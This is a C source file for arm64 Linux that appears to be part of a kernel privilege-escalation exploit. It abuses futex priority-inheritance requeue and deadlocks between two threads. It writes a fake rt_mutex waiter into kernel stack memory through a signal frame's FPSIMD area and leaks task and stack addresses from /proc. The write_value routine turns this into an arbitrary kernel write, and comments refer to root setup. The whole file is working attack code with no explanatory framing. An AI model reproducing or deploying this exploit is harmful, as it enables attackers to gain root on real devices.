#include "common.h"

/* futex.c -- futex PI primitive, SIGUSR2 signal-frame stamping, X/Y threads */

long raw_futex(volatile int *u1, long op, long val, long val2,
               volatile int *u2, long val3) {
  register long x0 __asm__("x0") = (long)u1;
  register long x1 __asm__("x1") = op;
  register long x2 __asm__("x2") = val;
  register long x3 __asm__("x3") = val2;
  register long x4 __asm__("x4") = (long)u2;
  register long x5 __asm__("x5") = val3;
  register long x8 __asm__("x8") = 98;
  __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3),
                   "r"(x4), "r"(x5), "r"(x8) : "memory", "cc");
  return x0;
}

long raw_sched_setscheduler(int tid, int policy, struct sched_param *param) {
  register long x0 __asm__("x0") = tid;
  register long x1 __asm__("x1") = policy;
  register long x2 __asm__("x2") = (long)param;
  register long x8 __asm__("x8") = 119;
  __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x8)
                   : "memory", "cc");
  return x0;
}

struct k_fpsimd_context {
  uint32_t magic, size, fpsr, fpcr;
  uint8_t vregs[32 * 16];
};

struct k_fpsimd_context *find_fpsimd(unsigned char *p, unsigned char *end) {
  while ((size_t)(end - p) >= 8) {
    uint32_t magic, size;
    memcpy(&magic, p, 4);
    memcpy(&size, p + 4, 4);
    if (!magic && !size) return NULL;
    if (size < 8 || (size & 15) || (size_t)(end - p) < size) return NULL;
    if (magic == UINT32_C(0x46508001) && size >= 0x210)
      return (struct k_fpsimd_context *)(void *)p;
    p += size;
  }
  return NULL;
}

#ifdef STAMP_DEBUG
static void dbg_stamp(const char *tag, long off, unsigned magic, unsigned size,
                      unsigned long v0, unsigned long v1, unsigned long v7) {
  char b[192];
  int n = snprintf(b, sizeof(b),
                   "[STAMP] %s off=%ld magic=0x%x size=0x%x "
                   "v0=0x%lx v1=0x%lx v7=0x%lx\n",
                   tag, off, magic, size, v0, v1, v7);
  if (n > 0) (void)write(1, b, (size_t)n);
}
#endif

void sigusr2(int sig, siginfo_t *info, void *opaque) {
  (void)sig;
  (void)info;
  ucontext_t *uc = opaque;
  unsigned char *start = uc->uc_mcontext.__reserved;
  struct k_fpsimd_context *fp = find_fpsimd(
      start, start + sizeof(uc->uc_mcontext.__reserved));

#ifdef STAMP_DEBUG
  if (fp)
    dbg_stamp("found", (long)((unsigned char *)fp - start),
              fp->magic, fp->size, 0, 0, 0);
  else
    dbg_stamp("no-fp", 0, 0, 0, 0, 0, 0);
#endif

  if (!fp || (size_t)STAMP_VREGS_OFF + WAITER_SIZE > sizeof(fp->vregs)) {
    atomic_store(&stamp_status, -1);
    atomic_store(&stamp_done, 1);
    return;
  }

  /* Fake rt_mutex lives at vregs+0x08 == H-0x2D8, in the same copied
   * FPSIMD local buffer as the waiter; zero it on every stamp. */
  memset(fp->vregs + FAKE_LOCK_VREGS_OFF, 0, FAKE_LOCK_SPAN);

  uint64_t *w = (uint64_t *)(void *)(fp->vregs + STAMP_VREGS_OFF);
  memset(w, 0, WAITER_SIZE);
  w[WAITER_TREE_ENTRY / 8 + 0] = atomic_load(&stamp_parent);
  w[WAITER_TREE_ENTRY / 8 + 1] = atomic_load(&stamp_value);
  w[WAITER_TREE_ENTRY / 8 + 2] = 0;
  w[WAITER_TASK / 8] = g_y_task;
  w[WAITER_LOCK / 8] = g_fake_lock;

#ifdef STAMP_DEBUG
  dbg_stamp("wrote", (long)((unsigned char *)w - start), 0, 0,
            (unsigned long)w[0], (unsigned long)w[1],
            (unsigned long)w[WAITER_LOCK / 8]);
#endif

  atomic_store(&stamp_status, 1);
  atomic_store(&stamp_done, 1);
}

int stamp_waiter(uint64_t parent, uint64_t value) {
  atomic_store(&stamp_parent, parent);
  atomic_store(&stamp_value, value);
  atomic_store(&stamp_status, 0);
  atomic_store(&stamp_done, 0);
  (void)syscall(SYS_tgkill, g_pid, g_tid_y, SIGUSR2);
  return atomic_load_explicit(&stamp_done, memory_order_acquire) &&
         atomic_load(&stamp_status) == 1;
}

void sigusr1(int sig) { (void)sig; }

void *thread_y(void *unused) {
  (void)unused;
  struct sigaction sa;
  char status_path[64];

  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = sigusr2;
  sa.sa_flags = SA_SIGINFO | SA_RESTART;
  sigemptyset(&sa.sa_mask);
  if (sigaction(SIGUSR2, &sa, NULL) != 0) {
    atomic_store(&y_ready, -1);
    return NULL;
  }

  int tid = (int)syscall(__NR_gettid);
  g_tid_y = tid;
  pr_info("Thread Y spawned, TID %d\n", tid);

  snprintf(status_path, sizeof(status_path), "/proc/self/task/%d/status", tid);
  g_y_task = leak_task_from_status(status_path);
  if (!g_y_task) { atomic_store(&y_ready, -1); return NULL; }

  g_syscall_sp = leak_syscall_sp();
  if (!g_syscall_sp) { atomic_store(&y_ready, -1); return NULL; }

  g_waiter = g_syscall_sp - WAITER_FROM_H;
  g_fake_lock = g_syscall_sp - FAKE_LOCK_FROM_H;
  pr_info("H=0x%016llx (H&0x3fff=0x%llx)\n",
          (unsigned long long)g_syscall_sp,
          (unsigned long long)(g_syscall_sp & UINT64_C(0x3fff)));
  pr_info("waiter=0x%016llx (H-0x%llx) fake_lock=0x%016llx (H-0x%llx)\n",
          (unsigned long long)g_waiter,
          (unsigned long long)WAITER_FROM_H,
          (unsigned long long)g_fake_lock,
          (unsigned long long)FAKE_LOCK_FROM_H);
  atomic_store_explicit(&y_ready, 1, memory_order_release);
  if (g_leak_only) return NULL;

  if (raw_futex(&pi2, LOCK_PI_PRIVATE, 0, 0, NULL, 0) != 0) return NULL;
  atomic_store(&y_locked_l2, 1);
  WAIT_UNTIL(atomic_load(&x_locked_l1), 10000, "X locks pi1");
  atomic_store(&y_parking, 1);

  pr_info("Thread Y: waiting requeue on cond futex...\n");
  (void)raw_futex(&cond, WAIT_REQUEUE_PI_PRIVATE, 0, 0, &pi1, 0);

  pr_info("Thread Y: stamping waiter into kernel stack...\n");
  int stamped = stamp_waiter(0, 0);
  atomic_store_explicit(&y_done, stamped ? 1 : -1, memory_order_release);

  for (;;) {
    if (atomic_load(&g_park_y)) {
      pause(); /* root setup done: keep the stack pinned without using CPU */
      continue;
    }
    if (atomic_exchange(&respray_ready, 0)) {
      stamped = stamp_waiter(atomic_load(&respray_parent),
                             atomic_load(&respray_value));
      atomic_store_explicit(&respray_done, stamped ? 1 : -1,
                            memory_order_release);
    }
    __asm__ volatile("yield" ::: "memory"); /* preserve the 2D58 write timing */
  }
  return NULL;
}

void *thread_x(void *unused) {
  (void)unused;
  pr_info("Thread X spawned\n");
  WAIT_UNTIL(atomic_load(&y_locked_l2), 10000, "Y locks pi2");
  if (raw_futex(&pi1, LOCK_PI_PRIVATE, 0, 0, NULL, 0) != 0) return NULL;
  atomic_store(&x_locked_l1, 1);
  atomic_store(&x_blocking, 1);
  pr_info("Thread X: blocking on pi2 to form deadlock...\n");
  (void)raw_futex(&pi2, LOCK_PI_PRIVATE, 0, 0, NULL, 0);
  (void)raw_futex(&pi1, UNLOCK_PI_PRIVATE, 0, 0, NULL, 0);
  (void)raw_futex(&pi2, UNLOCK_PI_PRIVATE, 0, 0, NULL, 0);
  atomic_store(&x_done, 1);
  return NULL;
}

long trigger_pi(void) {
  static int policy;
  struct sched_param p = {.sched_priority = 0};
  policy = policy == SCHED_OTHER ? SCHED_BATCH : SCHED_OTHER;
  return raw_sched_setscheduler(g_tid_y, policy, &p);
}

int write_value(uint64_t target, uint64_t value) {
  atomic_store(&respray_parent, (target - 8) & ~UINT64_C(3));
  atomic_store(&respray_value, value);
  atomic_store(&respray_done, 0);

  atomic_store_explicit(&respray_ready, 1, memory_order_release);
  if (!wait_atomic_ms(&respray_done, 10000)) {
    pr_error("PI arb-write respray timeout\n");
    return 0;
  }
  if (atomic_load(&respray_done) < 0) {
    pr_error("PI arb-write failed to stamp waiter\n");
    return 0;
  }
  return trigger_pi() == 0;
}

